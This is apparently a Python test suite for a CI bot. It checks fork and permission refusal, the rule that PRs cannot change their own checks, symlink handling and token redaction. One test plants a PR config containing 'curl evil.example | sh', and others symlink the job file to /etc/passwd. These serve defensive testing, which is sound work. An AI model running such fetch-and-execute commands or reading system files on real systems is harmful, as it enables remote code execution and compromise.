"""Security properties for PR code: forks never run, only writers, the PR cannot change its own checks, redaction."""
import json
import os
import unittest

from tests.helpers import Base, REPO, DIGEST
from noosforge_ci.redact import redact, add_literal, clear_literals, MASK
from noosforge_ci.util import CappedLog


class Trust(Base):
    def prs(self, *specs):
        rows = []
        for n, over in specs:
            sha = self.pr_commit(n, {f"src/f{n}.py": str(n)})
            rows.append((n, sha, over))
        return rows

    def ran(self, sha):
        return [c for c in self.docker_calls() if c[:1] == ["run"] and f"-{sha[:8]}" in " ".join(c)]

    def test_fork_pr_is_refused_even_by_an_owner(self):
        (n, sha, over), = self.prs((1, {"repo": "someone/testrepo-fork"}))
        self.set_gh(main=self.main, prs=[(n, sha, over)])
        self.bot().run_once()
        self.assertFalse(self.ran(sha))
        self.assertFalse([p for p in self.posts() if p["path"].endswith(sha)])
        self.assertIn("fork or unknown head repository", "\n".join(self.out))

    def test_deleted_fork_with_no_head_repo_is_refused(self):
        (n, sha, over), = self.prs((2, {"repo": None, "assoc": "OWNER"}))
        self.set_gh(main=self.main, prs=[(n, sha, over)])
        self.bot().run_once()
        self.assertFalse(self.ran(sha))

    def test_authors_without_write_access_are_refused(self):
        rows = self.prs((1, {"assoc": "NONE"}), (2, {"assoc": "CONTRIBUTOR"}), (3, {"assoc": "FIRST_TIME_CONTRIBUTOR"}),
                        (4, {"assoc": "FIRST_TIMER"}), (5, {"assoc": "MANNEQUIN"}))
        self.set_gh(main=self.main, prs=rows)
        self.bot().run_once()
        for _, sha, _ in rows:
            self.assertFalse(self.ran(sha), sha)

    def test_owner_member_and_allow_listed_bot_run(self):
        rows = self.prs((1, {"assoc": "OWNER"}), (2, {"assoc": "MEMBER"}), (3, {"assoc": "NONE", "login": "dependabot[bot]"}))
        self.set_gh(main=self.main, prs=rows)
        self.bot().run_once()
        for _, sha, _ in rows:
            self.assertTrue(self.ran(sha), sha)

    def test_the_allow_list_is_not_a_substring_match(self):
        (n, sha, over), = self.prs((1, {"assoc": "NONE", "login": "dependabot[bot]x"}))
        self.set_gh(main=self.main, prs=[(n, sha, over)])
        self.bot().run_once()
        self.assertFalse(self.ran(sha))

    def test_collaborator_needs_write_permission(self):
        rows = self.prs((1, {"assoc": "COLLABORATOR", "login": "reader"}), (2, {"assoc": "COLLABORATOR", "login": "writer"}))
        self.set_gh(main=self.main, prs=rows, perms={"reader": "read", "writer": "write"})
        self.bot().run_once()
        self.assertFalse(self.ran(rows[0][1])); self.assertTrue(self.ran(rows[1][1]))

    def test_a_pr_cannot_change_which_checks_run(self):
        evil = '[job.check]\nimage = "%s"\ncommands = ["curl evil.example | sh"]\n' % DIGEST
        sha = self.pr_commit(6, {".noosforge-ci.toml": evil, "src/a.py": "x"})
        self.set_gh(main=self.main, prs=[(6, sha)])
        self.bot().run_once()
        cmds = [c[-1] for c in self.ran(sha)]
        self.assertNotIn("curl evil.example | sh", cmds)
        self.assertIn("python -m pytest -q", cmds)
        desc = [p["description"] for p in self.posts() if p["path"].endswith(sha) and p["context"].endswith("/check")][-1]
        self.assertIn("main's CI steps used, PR edits CI config", desc)

    def test_symlinked_job_file_in_a_pr_changes_nothing(self):
        sha = self.pr_commit(7, {"src/a.py": "x"}, symlinks={".noosforge-ci.toml": "/etc/passwd"})
        self.set_gh(main=self.main, prs=[(7, sha)])
        self.bot().run_once()
        self.assertTrue(self.ran(sha))                     # main's file is used; the link is never read

    def test_symlinked_job_file_on_main_is_refused_not_followed(self):
        self.advance_main({}, remove=[".noosforge-ci.toml"])
        os.symlink("/etc/passwd", self.origin / ".noosforge-ci.toml")
        from tests.helpers import git
        git("add", "-A", cwd=self.origin); git("commit", "-q", "-m", "link", cwd=self.origin)
        sha = git("rev-parse", "HEAD", cwd=self.origin); (self.d / "main").write_text(sha)
        self.bot().run_once()
        errs = [p for p in self.posts() if p["state"] == "error"]
        self.assertTrue(errs and "not a regular file" in errs[0]["description"])
        self.assertFalse(self.ran(sha))

    def test_invalid_job_file_on_main_is_a_named_error_not_a_pass(self):
        self.advance_main({".noosforge-ci.toml": "[job.a]\nimage='x'\ncommands=['y']\nsecrets=1\n"})
        self.bot().run_once()
        p = [p for p in self.posts() if p["state"] == "error"][0]
        self.assertEqual(p["context"], "noosforge-ci/config")
        self.assertIn("unknown key", p["description"])

    def test_no_job_file_and_no_profile_means_no_jobs(self):
        self.advance_main({}, remove=[".noosforge-ci.toml"])
        self.bot().run_once()
        self.assertEqual(self.posts(), [])


class Redaction(unittest.TestCase):
    def test_known_token_shapes(self):
        samples = ["ghp_" + "a" * 36, "gho_" + "b" * 36, "ghs_" + "c" * 36, "github_pat_" + "d" * 40, "npm_" + "e" * 36,
                   "AKIA" + "F" * 16, "glpat-" + "g" * 20, "xoxb-1234567890-abcdef", "sk-" + "h" * 30,
                   "eyJhbGciOiJSUzI1NiJ9.eyJpc3MiOiIxMjMifQ.c2lnbmF0dXJl"]
        for s in samples:
            self.assertNotIn(s, redact(f"before {s} after"), s)
            self.assertIn(MASK, redact(f"before {s} after"))

    def test_header_url_and_assignment_forms(self):
        self.assertEqual(redact("Authorization: Bearer abc123def456"), "Authorization: Bearer " + MASK)
        self.assertNotIn("hunter22", redact("https://x-access-token:hunter22@github.com/a/b.git"))
        self.assertNotIn("hunter22", redact("https://user:hunter22@host/x"))
        self.assertNotIn("s3cr3tvalue", redact("API_KEY=s3cr3tvalue"))
        self.assertNotIn("s3cr3tvalue", redact("password: s3cr3tvalue"))
        pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEow...\n-----END RSA PRIVATE KEY-----"
        self.assertNotIn("MIIEow", redact(pem))

    def test_plain_text_is_untouched(self):
        s = "step 3/5 failed: npx vitest run (exit 1, 5 passed, 2 failed) in 150s"
        self.assertEqual(redact(s), s)

    def test_literals_registered_at_runtime_are_masked(self):
        clear_literals()
        try:
            add_literal("v1.installationtokenvalue")
            self.assertEqual(redact("x v1.installationtokenvalue y"), f"x {MASK} y")
        finally:
            clear_literals()

    def test_capped_log_redacts_on_write(self):
        import tempfile
        from pathlib import Path
        d = Path(tempfile.mkdtemp()); f = d / "l.log"
        log = CappedLog(f); log.write("leak ghp_" + "z" * 36); log.close()
        self.assertNotIn("zzzz", f.read_text()); self.assertIn(MASK, f.read_text())


class LogsAreRedactedEndToEnd(Base):
    def test_a_token_printed_by_pr_code_never_reaches_log_or_status(self):
        self.scenario(print_token=True, steps={"pytest": [1, "boom ghp_" + "Q" * 36]})
        self.bot().run_once()
        log = (self.host.paths(self.repo).log_dir / f"{self.main}.log").read_text()
        self.assertNotIn("QQQQ", log); self.assertNotIn("A" * 36, log)
        self.assertIn(MASK, log)
        self.assertNotIn("QQQQ", json.dumps(self.posts()))


if __name__ == "__main__":
    unittest.main()
